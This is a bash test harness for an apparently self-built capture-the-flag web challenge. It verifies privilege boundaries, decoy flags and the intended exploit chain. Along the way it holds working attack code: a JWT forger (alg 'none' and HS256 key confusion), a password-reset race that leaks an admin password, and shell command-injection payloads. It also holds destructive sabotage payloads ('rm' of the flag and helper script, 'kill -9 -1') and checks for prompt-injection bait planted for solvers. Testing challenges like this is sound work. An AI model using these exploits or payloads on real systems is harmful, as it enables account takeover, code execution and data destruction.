#!/usr/bin/env bash
set -uo pipefail

cd "$(dirname "$0")/.." || exit 1

IMAGE=wpctf/config-confidential:verify
FLAG='WPCTF{v3r1fy_0nly_n0t_th3_r34l_0n3}'
NAME=cc-verify
PORT=${PORT:-19443}
GUEST_USER=visitor
GUEST_PASS='Sr7-Field.Access!24'
WORK=$(mktemp -d)
PASS=0
FAIL=0

green() { printf '\033[32m%s\033[0m\n' "$1"; }
red() { printf '\033[31m%s\033[0m\n' "$1"; }

ok() { green "  PASS  $1"; PASS=$((PASS + 1)); }
no() { red "  FAIL  $1"; FAIL=$((FAIL + 1)); }
check() { if [ "$1" = "0" ]; then ok "$2"; else no "$2"; fi; }

section() { printf '\n\033[1m== %s ==\033[0m\n' "$1"; }

cleanup() { docker rm -f "$NAME" >/dev/null 2>&1; rm -rf "$WORK"; }
trap cleanup EXIT

RUN_OPTS="--security-opt no-new-privileges:true --cap-drop ALL
          --cap-add CHOWN --cap-add SETUID --cap-add SETGID
          --cap-add DAC_OVERRIDE --cap-add FOWNER
          --pids-limit 512 --memory 768m --tmpfs /tmp:size=16m,mode=1777"

start() {
	docker rm -f "$NAME" >/dev/null 2>&1
	docker run -d --name "$NAME" $RUN_OPTS -p "${PORT}:8443" -e FLAG="$FLAG" "$IMAGE" >/dev/null || return 1
	for _ in $(seq 60); do
		if curl -sk --max-time 2 "https://127.0.0.1:${PORT}/api/general/serial-number" \
			>/dev/null 2>&1; then
			return 0
		fi
		sleep 0.5
	done
	return 1
}

api() { curl -sk --max-time 30 "$@"; }
code() { curl -sk --max-time 30 -o /dev/null -w '%{http_code}' "$@"; }

B="https://127.0.0.1:${PORT}"

guest_token() {
	api -H 'Content-Type: application/json' \
		-d "{\"username\":\"${GUEST_USER}\",\"password\":\"${GUEST_PASS}\"}" \
		"$B/api/login" | sed -n 's/.*"token":"\([^"]*\)".*/\1/p'
}

forge() {
	local token="$1" role="$2" alg="$3" keyfile="$4"
	TOKEN="$token" ROLE="$role" ALG="$alg" KEYFILE="$keyfile" \
		uv run --quiet python - <<'PY'
import base64, hashlib, hmac, json, os

def b64u(raw): return base64.urlsafe_b64encode(raw).rstrip(b"=").decode()
def b64u_dec(t): return base64.urlsafe_b64decode(t + "=" * (-len(t) % 4))

alg = os.environ["ALG"]
claims = json.loads(b64u_dec(os.environ["TOKEN"].split(".")[1]))
claims["role"] = os.environ["ROLE"]
header = b64u(json.dumps({"alg": alg, "typ": "JWT"}).encode())
body = b64u(json.dumps(claims, separators=(",", ":")).encode())
if alg == "none":
    print(f"{header}.{body}.")
else:
    with open(os.environ["KEYFILE"], "rb") as fh:
        secret = fh.read()
    sig = hmac.new(secret, f"{header}.{body}".encode(), hashlib.sha256).digest()
    print(f"{header}.{body}.{b64u(sig)}")
PY
}

race_admin() {
	BASE="$B" uv run --quiet python - <<'PY'
import json, os, ssl, threading, urllib.request

base = os.environ["BASE"]
ctx = ssl.create_default_context()
ctx.check_hostname = False
ctx.verify_mode = ssl.CERT_NONE

def post(path, body):
    req = urllib.request.Request(base + path, json.dumps(body).encode(),
                                 {"Content-Type": "application/json"})
    try:
        with urllib.request.urlopen(req, context=ctx, timeout=30) as r:
            return r.status, json.loads(r.read() or b"{}")
    except urllib.error.HTTPError as e:
        return e.code, {}

found = []
def guest():
    _, body = post("/api/users/password-reset", {"username": "visitor"})
    shown = body.get("temporaryPassword", "")
    if shown and post("/api/login", {"username": "admin", "password": shown})[0] == 200:
        found.append(shown)
def admin():
    post("/api/users/password-reset", {"username": "admin"})

for _ in range(40):
    threads = [threading.Thread(target=f) for _ in range(8) for f in (guest, admin)]
    for t in threads: t.start()
    for t in threads: t.join()
    if found:
        print(found[0])
        break
PY
}

login_token() {
	api -H 'Content-Type: application/json' \
		--data-raw "{\"username\":\"$1\",\"password\":\"$2\"}" \
		"$B/api/login" | sed -n 's/.*"token":"\([^"]*\)".*/\1/p'
}

reset() {
	api -H 'Content-Type: application/json' -d "{\"username\":\"$1\"}" \
		"$B/api/users/password-reset"
}

put_as() {
	local token="$1" pid="$2" value="$3" esc
	esc=$(printf '%s' "$value" | sed -e 's/\\/\\\\/g' -e 's/"/\\"/g')
	api -X PUT -H "Authorization: Bearer $token" \
		-H 'Content-Type: application/json' \
		--data-raw "{\"id\":${pid},\"value\":\"${esc}\"}" \
		"$B/api/general/parameter"
}

section "1. build"
if docker build -q -t "$IMAGE" . >/dev/null; then ok "image builds"; else no "image builds"; exit 1; fi

section "2. autosolve, three fresh containers"
for run in 1 2 3; do
	if ! start; then no "run ${run}: container did not come up"; continue; fi
	out=$(uv run --quiet solve/solve.py --host 127.0.0.1 --port "$PORT" 2>&1)
	got=$(printf '%s' "$out" | sed -n 's/^flag: //p')
	secs=$(printf '%s' "$out" | sed -n 's/^solved in \([0-9]*\)s/\1/p')
	if [ "$got" = "$FLAG" ]; then
		ok "run ${run}: flag recovered in ${secs:-?}s"
		if [ -n "$secs" ] && [ "$secs" -lt 240 ]; then
			ok "run ${run}: under the 240s budget"
		else
			no "run ${run}: took ${secs:-?}s, budget is 240s"
		fi
	else
		no "run ${run}: got '${got}'"
		printf '%s\n' "$out" | tail -20
	fi
done

section "3. privilege boundary"
start || { no "container did not come up"; exit 1; }

docker exec -u www "$NAME" cat /etc/station/flag >/dev/null 2>&1
[ $? -ne 0 ] && ok "www cannot read /etc/station/flag" \
             || no "www CAN read the flag - boundary is fake"

perms=$(docker exec "$NAME" stat -c '%a %U:%G' /etc/station/flag)
[ "$perms" = "440 root:netroute" ] && ok "flag is 440 root:netroute" \
                                   || no "flag perms are '$perms'"

docker exec -u www "$NAME" sh -c 'id -nG' 2>/dev/null | grep -qw station \
	&& ok "www is in the station group (broker reachable)" \
	|| no "www cannot reach the broker"

docker exec -u netroute "$NAME" sh -c 'cat /etc/station/flag' >/dev/null 2>&1 \
	&& ok "the helper account can read the flag (step 3 works)" \
	|| no "the helper account cannot read the flag - step 3 is unsolvable"

docker exec -u netroute "$NAME" sh -c 'echo x > /etc/station/flag' 2>/dev/null \
	&& no "the helper account CAN overwrite the flag" \
	|| ok "the helper account cannot overwrite the flag"

docker exec -u netroute "$NAME" sh -c 'echo x > /usr/libexec/station/netroute-init.sh' 2>/dev/null \
	&& no "the helper account CAN rewrite the helper script" \
	|| ok "the helper account cannot rewrite the helper script"

docker exec -u netroute "$NAME" sh -c 'rm -f /usr/libexec/station/netroute-init.sh' 2>/dev/null \
	&& no "the helper account CAN delete the helper script" \
	|| ok "the helper account cannot delete the helper script"

docker exec -u netroute "$NAME" sh -c 'touch /var/log/station/pwned' 2>/dev/null \
	&& no "the helper account CAN write into the served log directory" \
	|| ok "the helper account cannot write into the served log directory"

docker exec -u netroute "$NAME" sh -c 'kill -0 1' 2>/dev/null \
	&& no "the helper account CAN signal the web interface" \
	|| ok "the helper account cannot signal the web interface"

docker exec -u netroute "$NAME" sh -c 'id -nG' 2>/dev/null | grep -qw station \
	&& no "the helper account is in the station group (it can reach the broker)" \
	|| ok "the helper account cannot reach the broker"

section "4. flag hygiene"
scan="grep -rlF --exclude-dir=proc --exclude-dir=sys --exclude-dir=dev"
docker run --rm --entrypoint sh "$IMAGE" -c "$scan '$FLAG' / 2>/dev/null" \
	> "$WORK/flagleak.txt"
[ ! -s "$WORK/flagleak.txt" ] && ok "the flag is in no image layer" \
	|| { no "the flag is baked into the image:"; cat "$WORK/flagleak.txt"; }

docker run --rm --entrypoint sh "$IMAGE" -c "$scan 'WPCTF{' / 2>/dev/null" \
	| grep -v '^/var/log/station/' > "$WORK/shapeleak.txt"
[ ! -s "$WORK/shapeleak.txt" ] && ok "no flag-shaped strings outside the log corpus" \
	|| { no "flag-shaped strings found:"; cat "$WORK/shapeleak.txt"; }

docker exec "$NAME" grep -rlF "$FLAG" /var/log/station /www /opt 2>/dev/null >"$WORK/runleak.txt"
[ ! -s "$WORK/runleak.txt" ] && ok "runtime flag appears only in /etc/station/flag" \
                            || { no "flag leaked to:"; cat "$WORK/runleak.txt"; }

section "5. decoys"
api -o "$WORK/station.log" "$B/logs/station.log"
api -o "$WORK/access.log" "$B/logs/access.log"
[ -s "$WORK/station.log" ] && [ -s "$WORK/access.log" ] \
	&& ok "the log corpus is served ($(wc -c < "$WORK/station.log") bytes of station.log)" \
	|| { no "could not fetch the log corpus"; }

decoy=$(api "$B/logs/flag.txt")
[ -n "$decoy" ] && [ "$decoy" != "$FLAG" ] \
	&& ok "the naive path (/logs/flag.txt) returns a wrong flag: $decoy" \
	|| no "decoy flag.txt is missing or equals the real flag"

n=$(grep -c 'flagd' "$WORK/station.log")
[ "$n" -ge 3 ] && ok "$n prompt-injection bait lines present" || no "only $n bait lines"

n=$(grep -c 'cached commissioning banner' "$WORK/station.log")
[ "$n" -ge 2 ] && ok "$n decoy flags in the corpus" || no "only $n decoy flags"

if grep -qF "$FLAG" "$WORK/station.log"; then
	no "the real flag is in the log corpus"
else
	ok "the real flag is not in the log corpus"
fi

grep -oE 'user=[^&]+&pwd=[^ &"]+' "$WORK/access.log" | sort -u > "$WORK/creds.txt"
n=$(grep -c . "$WORK/creds.txt")
[ "$n" -ge 10 ] && ok "$n distinct credentials in the access log to chase" \
               || no "only $n credentials in the corpus"

worked=0
while IFS= read -r pair; do
	u=$(printf '%s' "$pair" | sed -n 's/^user=\([^&]*\)&.*/\1/p')
	p=$(printf '%s' "$pair" | sed -n 's/.*&pwd=\(.*\)$/\1/p')
	p=$(printf '%b' "${p//%/\\x}")
	c=$(code -H 'Content-Type: application/json' \
		--data-raw "{\"username\":\"${u}\",\"password\":\"${p}\"}" "$B/api/login")
	[ "$c" = "200" ] && { worked=1; red "    $u works"; }
done < "$WORK/creds.txt"
check "$worked" "not one credential from the log corpus logs in"

nv=$(grep -c 'reset for visitor: temporary password staged in /run/station/pwreset.tmp' "$WORK/station.log")
na=$(grep -c 'reset for admin: temporary password staged in /run/station/pwreset.tmp' "$WORK/station.log")
[ "$nv" -ge 1 ] && [ "$na" -ge 1 ] \
	&& ok "the corpus shows guest and admin resets staged in the same file" \
	|| no "the honest hint about the shared staging file is missing ($nv/$na)"

section "6. mandatoriness"

c=$(code -X PUT -H 'Content-Type: application/json' \
	-d '{"id":1337,"value":"eth0.2"}' "$B/api/general/parameter")
[ "$c" = "401" ] && ok "(a) parameter write without a session -> 401" \
                 || no "(a) expected 401, got $c"

codes=$(api -o /dev/null -w '%{http_code} ' \
	-X PUT -H 'Content-Type: application/json' \
	-d '{"id":1337,"value":"eth0.2"}' "$B/api/general/parameter" \
	--next -sk -o /dev/null -w '%{http_code} ' \
	-X PUT -H 'Content-Type: application/json' \
	-d '{"id":1337,"value":"eth0.2"}' "$B/api/general/parameter" \
	--next -sk -o /dev/null -w '%{http_code}' "$B/api/general/serial-number")
[ "$codes" = "401 401 200" ] \
	&& ok "(a) refused writes reuse one connection cleanly (got: $codes)" \
	|| no "(a) keep-alive desynchronised after a refused write: $codes"

GUEST=$(guest_token)
[ -n "$GUEST" ] && ok "(b) the published guest credential logs in" \
              || { no "(b) guest login failed"; exit 1; }

role=$(api -H 'Content-Type: application/json' \
	-d "{\"username\":\"${GUEST_USER}\",\"password\":\"${GUEST_PASS}\"}" \
	"$B/api/login" | sed -n 's/.*"role":"\([^"]*\)".*/\1/p')
[ "$role" = "visitor" ] && ok "(b) it is a guest account, role '$role'" \
                        || no "(b) the published account has role '$role'"

listing=$(api -H "Authorization: Bearer $GUEST" "$B/api/general/parameters")
[ "$listing" = "[]" ] && ok "(c) the guest parameter listing is empty" \
                      || no "(c) guest listing returned: ${listing:0:120}"

visible=0
for pid in 1 4 451 580 604 1337 13 99999 700 1000 1336 1338; do
	c=$(code -H "Authorization: Bearer $GUEST" "$B/api/general/parameter/${pid}")
	[ "$c" = "403" ] || { visible=1; red "    id $pid answered $c to a guest"; }
done
check "$visible" "(c) real and imaginary ids both answer 403 to the guest role"

for pid in 604 1337 99999; do
	r=$(put_as "$GUEST" "$pid" 'eth0.2')
	printf '%s' "$r" | grep -q 'not allowed for this role' \
		|| { visible=1; red "    write to id $pid told a guest: $r"; }
done
check "$visible" "(c) guest writes are refused identically whether the id exists"

r=$(put_as "$GUEST" 604 1)
printf '%s' "$r" | grep -q '"service"' \
	&& ok "(d) the refusal names the role that would be allowed" \
	|| no "(d) the refusal does not say which role is needed: $r"

api "$B/assets/jwt-public.pem" > "$WORK/pub.pem"
openssl rsa -pubin -in "$WORK/pub.pem" -noout >/dev/null 2>&1 \
	&& ok "(e) the public signing key is published and parses" \
	|| no "(e) the published PEM is not a valid public key"

printf '%s' "$GUEST" | cut -d. -f1,2 | tr -d '\n' > "$WORK/si.bin"
TOKEN="$GUEST" uv run --quiet python - > "$WORK/sig.bin" <<'PY'
import base64, os, sys
sig = os.environ["TOKEN"].split(".")[2]
sys.stdout.buffer.write(base64.urlsafe_b64decode(sig + "=" * (-len(sig) % 4)))
PY
openssl dgst -sha256 -verify "$WORK/pub.pem" -signature "$WORK/sig.bin" "$WORK/si.bin" \
	>/dev/null 2>&1 \
	&& ok "(e) openssl verifies a token this station issued against the published key" \
	|| no "(e) openssl will not verify an issued token, the signing code is wrong"

for variant in "HS256 $WORK/pub.pem" "none /dev/null"; do
	forged=$(forge "$GUEST" admin $variant)
	c=$(code -H "Authorization: Bearer $forged" "$B/api/general/parameter/1337")
	[ "$c" = "401" ] && ok "(e) a token re-signed with alg ${variant%% *} is refused" \
	                 || no "(e) alg ${variant%% *} answered $c, the old shortcut works"
done

mangled="${GUEST%?}"
c=$(code -H "Authorization: Bearer $mangled" "$B/api/general/parameters")
[ "$c" = "401" ] && ok "(e) a truncated signature is refused" \
                 || no "(e) a mangled signature answered $c"

r=$(reset visitor)
temp=$(printf '%s' "$r" | sed -n 's/.*"temporaryPassword":"\([^"]*\)".*/\1/p')
[ -n "$temp" ] && ok "(f) a guest reset shows the temporary password ($temp)" \
               || no "(f) the guest reset did not show a password: $r"
[ -n "$(login_token visitor "$temp")" ] && ok "(f) that temporary password signs the guest in" \
                                        || no "(f) the guest's own temporary password does not work"
[ -n "$(guest_token)" ] && ok "(f) the guest's printed password keeps working after a reset" \
                        || no "(f) a reset locked the printed guest password out"
[ -z "$(login_token admin "$temp")" ] && ok "(f) the guest's temporary password is not an admin one" \
                                     || no "(f) a guest temporary password signs in as admin"

r=$(reset admin)
printf '%s' "$r" | grep -q 'temporaryPassword' \
	&& no "(f) the admin reset shows its password: $r" \
	|| ok "(f) the admin reset sends its password elsewhere and shows nothing"
c=$(code -H 'Content-Type: application/json' -d '{"username":"service"}' "$B/api/users/password-reset")
[ "$c" = "409" ] && ok "(f) the service account has no recovery contact (409)" \
                 || no "(f) the service reset answered $c"

leaked=0
for _ in $(seq 10); do
	reset admin >/dev/null
	t=$(reset visitor | sed -n 's/.*"temporaryPassword":"\([^"]*\)".*/\1/p')
	[ -n "$(login_token admin "$t")" ] && leaked=1
done
check "$leaked" "(g) ten admin resets each followed by a guest reset leak nothing"

ADMIN_TEMP=$(race_admin)
[ -n "$ADMIN_TEMP" ] && ok "(h) overlapping resets show the guest an admin password" \
                     || { no "(h) the race never produced an admin password"; exit 1; }
ADMIN=$(login_token admin "$ADMIN_TEMP")
c=$(code -H "Authorization: Bearer $ADMIN" "$B/api/general/parameter/1337")
[ "$c" = "200" ] && ok "(h) the leaked password signs in as admin and reads configuration" \
                 || no "(h) the leaked password did not give configuration access (http $c)"
[ -n "$(login_token admin "$ADMIN_TEMP")" ] \
	&& ok "(h) a leaked password still works for a second sign-in (two teams can share one)" \
	|| no "(h) a leaked password was single use, teams would race each other for it"

r=$(put_as "$ADMIN" 1337 'eth0.2')
printf '%s' "$r" | grep -q 'read-only (conditional' \
	&& ok "(i) id 1337 reports a conditional lock until 604 is moved" \
	|| no "(i) 1337 was writable before the unlock: $r"

r=$(put_as "$ADMIN" 5 '4')
printf '%s' "$r" | grep -q 'read-only' && ! printf '%s' "$r" | grep -q 'conditional' \
	&& ok "(i) plain read-only parameters are distinguishable from conditional ones" \
	|| no "(i) read-only responses are not distinguishable: $r"

c=$(code -H "Authorization: Bearer $ADMIN" "$B/tmp/helper_output")
[ "$c" = "404" ] && ok "(j) no dedicated helper-output endpoint exists" \
                 || no "(j) /tmp/helper_output returned $c (it should be gone)"

n=$(api -H "Authorization: Bearer $ADMIN" "$B/logs/station.log" | grep -c 'netroute-init')
[ "$n" = "0" ] && ok "(j) no helper output before any injection" \
                 || no "(j) $n netroute lines in the log before exploitation"

n=$(api "$B/logs/station.log" | grep -c 'netroute-init')
[ "$n" = "0" ] && ok "(j) anonymous view shows no session activity" \
                 || no "(j) $n netroute lines visible without a session"

put_as "$ADMIN" 604 1 >/dev/null
r=$(put_as "$ADMIN" 1337 'eth0.2')
printf '%s' "$r" | grep -q 'NO ERROR' \
	&& ok "(i) 1337 becomes writable once 604 is off its default" \
	|| no "(i) 1337 still not writable after the unlock: $r"

before=$(api -D - -o /dev/null -H "Authorization: Bearer $ADMIN" \
	-H 'Range: bytes=-1' "$B/logs/station.log" \
	| sed -n 's/.*content-range: bytes [0-9]*-[0-9]*\/\([0-9]*\).*/\1/Ip' | tr -d '\r')
for pid in $(seq 1 1999); do
	[ "$pid" = "1337" ] && continue
	put_as "$ADMIN" "$pid" 'eth0.2' >/dev/null
done
fresh=$(api -H "Authorization: Bearer $ADMIN" -H "Range: bytes=${before}-" "$B/logs/station.log")
if printf '%s' "$fresh" | grep -q '\[ctrl\] running'; then
	no "(k) a parameter other than 1337 invoked a helper script"
	printf '%s\n' "$fresh" | grep '\[ctrl\] running' | head -3
else
	ok "(k) sweeping every other id with a string value invokes no helper script"
fi

put_as "$ADMIN" 604 1 >/dev/null

blocked_ok=1
for payload in 'a;id' 'a|id' 'a&id' 'a`id`' 'a id' 'a>x' 'a\\id' 'a<x' "a'id'" 'a"id"'; do
	r=$(put_as "$ADMIN" 1337 "$payload")
	printf '%s' "$r" | grep -q 'argument not valid' \
		|| { blocked_ok=0; red "    not blocked: $payload -> $r"; }
done
check "$((1 - blocked_ok))" "(l) shell metacharacters and whitespace are all rejected"

loose=0
for pid in 580 629 659 613 620 627 634 641; do
	r=$(put_as "$ADMIN" "$pid" 'eth0.2$(id)')
	printf '%s' "$r" | grep -q 'argument not valid' \
		|| { loose=1; red "    id $pid accepted a substitution: $r"; }
done
check "$loose" "(m) the plausible sibling settings all validate strictly"

uv run --quiet python - <<'PY'
import re, sys
LOOSE = re.compile(r"[A-Za-z0-9._-]+")
payload = "a$(cat$IFS/*/*/flag)"
unanchored_accepts = bool(LOOSE.match(payload))
anchored_accepts = bool(re.compile(r"[A-Za-z0-9._-]+\Z").match(payload))
sys.exit(0 if (unanchored_accepts and not anchored_accepts) else 1)
PY
check "$?" "(n) anchoring the validator regex would kill the injection"

r=$(put_as "$ADMIN" 1337 'eth0.2$(cat${IFS}/etc/station/flag)')
printf '%s' "$r" | grep -q 'out of range' \
	&& ok "(o) the full-path payload is refused as too long" \
	|| no "(o) the full-path payload answered: $r"
r=$(put_as "$ADMIN" 1337 'a$(cat$IFS/*/*/flag)')
printf '%s' "$r" | grep -q 'NO ERROR' \
	&& ok "(o) a twenty-character payload is accepted" \
	|| no "(o) the short payload answered: $r"
api -H "Authorization: Bearer $ADMIN" "$B/api/general/parameter/1337" | grep -q '"maxLength":20' \
	&& ok "(o) the parameter states its maximum length" \
	|| no "(o) maxLength is not published for 1337"

section "7. tenant isolation (one unit, many teams)"
start || { no "container did not come up"; exit 1; }

TA=$(login_token admin "$(race_admin)")
TB=$(login_token admin "$(race_admin)")
[ -n "$TA" ] && [ -n "$TB" ] && [ "$TA" != "$TB" ] \
	&& ok "two teams each win the race and get two distinct sessions" \
	|| no "could not open two independent admin sessions"

put_as "$TA" 604 1 >/dev/null
r=$(put_as "$TB" 1337 'eth0.2')
printf '%s' "$r" | grep -q 'read-only (conditional' \
	&& ok "team A unlocking 604 does not unlock 1337 for team B" \
	|| no "unlock leaked across sessions: $r"

put_as "$TA" 4 999 >/dev/null
vb=$(api -H "Authorization: Bearer $TB" "$B/api/general/parameter/4" \
	| sed -n 's/.*"value":"\([^"]*\)".*/\1/p')
[ "$vb" = "120" ] && ok "team A's parameter writes are invisible to team B" \
                  || no "team B sees A's value for parameter 4: $vb"

put_as "$TA" 1337 'eth0.2$(id)' >/dev/null
printf '%s' "$(api -H "Authorization: Bearer $TA" "$B/logs/station.log")" \
	| grep -q 'uid=[0-9]*(netroute)' \
	&& ok "team A gets its own helper output in the control log" \
	|| no "team A could not read its own helper output"

printf '%s' "$(api -H "Authorization: Bearer $TA" "$B/logs/station.log")" \
	| grep -q 'uid=0(root)' \
	&& no "the helper ran as root" \
	|| ok "the helper ran as netroute, not root"

n=$(api -H "Authorization: Bearer $TB" "$B/logs/station.log" | grep -c 'uid=[0-9]*(netroute)')
[ "$n" = "0" ] && ok "team B cannot read team A's helper output" \
                 || no "helper output leaked across sessions ($n)"

n=$(api -H "Authorization: Bearer $TB" "$B/logs/station.log" | grep -c 'netroute-init')
[ "$n" = "0" ] && ok "team A's control-log lines are absent from team B's view" \
               || no "$n control lines leaked into team B's log view"

n=$(api "$B/logs/station.log" | grep -c 'netroute-init')
[ "$n" = "0" ] && ok "the anonymous log view shows no session activity at all" \
               || no "$n control lines visible without a session"

for payload in 'a$(rm$IFS*/*/flag)' 'a$(rm$IFS*/*/*/n*)' 'a$(kill$IFS-9$IFS-1)'; do
	r=$(put_as "$TA" 1337 "$payload")
	printf '%s' "$r" | grep -q 'NO ERROR' || red "    sabotage not even accepted: $payload -> $r"
done

sleep 1
code=$(code "$B/")
[ "$code" = "200" ] && ok "the unit survives team A's sabotage attempts" \
                    || no "the unit is down after team A's sabotage (HTTP $code)"

put_as "$TB" 604 1 >/dev/null
put_as "$TB" 1337 'a$(cat$IFS/*/*/flag)' >/dev/null
out=$(api -H "Authorization: Bearer $TB" "$B/logs/station.log")
printf '%s' "$out" | grep -q "$FLAG" \
	&& ok "team B still reads the real flag after team A's sabotage" \
	|| no "team A spoiled the flag for team B"
printf '%s' "$out" | grep -q 'n1c3_try_but_th3_l0gs_l13' \
	&& no "team B read the decoy flag - team A swapped the record" \
	|| ok "team B did not get handed the decoy"

docker rm -f cc-verify-2 >/dev/null 2>&1
docker run -d --name cc-verify-2 $RUN_OPTS -p "$((PORT + 1)):8443" -e FLAG="$FLAG" "$IMAGE" >/dev/null
for _ in $(seq 60); do
	curl -sk --max-time 2 "https://127.0.0.1:$((PORT + 1))/api/general/serial-number" \
		>/dev/null 2>&1 && break
	sleep 0.5
done
c=$(code -H "Authorization: Bearer $TA" \
	"https://127.0.0.1:$((PORT + 1))/api/general/parameter/1337")
[ "$c" = "401" ] && ok "a token issued by one unit is refused by another" \
                 || no "a token from one unit worked on a second unit (http $c)"
docker rm -f cc-verify-2 >/dev/null 2>&1

s1=$(api -o /dev/null -w '%{size_download}' "$B/logs/access.log")
api -o /dev/null "$B/"
api -o /dev/null "$B/api/general/serial-number"
s2=$(api -o /dev/null -w '%{size_download}' "$B/logs/access.log")
[ "$s1" = "$s2" ] && ok "the served access.log is static ($s1 bytes)" \
                  || no "access.log grew from $s1 to $s2 - live traffic is being served"

blocked=0
for _ in $(seq 25); do
	c=$(code -H 'Content-Type: application/json' \
		-d "{\"username\":\"${GUEST_USER}\",\"password\":\"definitely-wrong\"}" \
		"$B/api/login")
	[ "$c" = "401" ] || { blocked=1; red "    login answered $c, expected 401"; }
done
check "$blocked" "25 wrong sign-ins in a row all answer 401, never 423 or 429"

[ -n "$(guest_token)" ] && ok "the correct credential still works straight afterwards" \
               || no "the correct credential stopped working after wrong guesses"

blocked=0
for pid in $(seq 1 60); do
	c=$(code -X PUT -H "Authorization: Bearer $TA" -H 'Content-Type: application/json' \
		--data-raw "{\"id\":${pid},\"value\":\"1\"}" "$B/api/general/parameter")
	[ "$c" = "429" ] && { blocked=1; break; }
done
check "$blocked" "60 parameter writes back to back are never rate limited"

section "summary"
printf '%d passed, %d failed\n' "$PASS" "$FAIL"
[ "$FAIL" -eq 0 ] || exit 1
green "all checks passed"
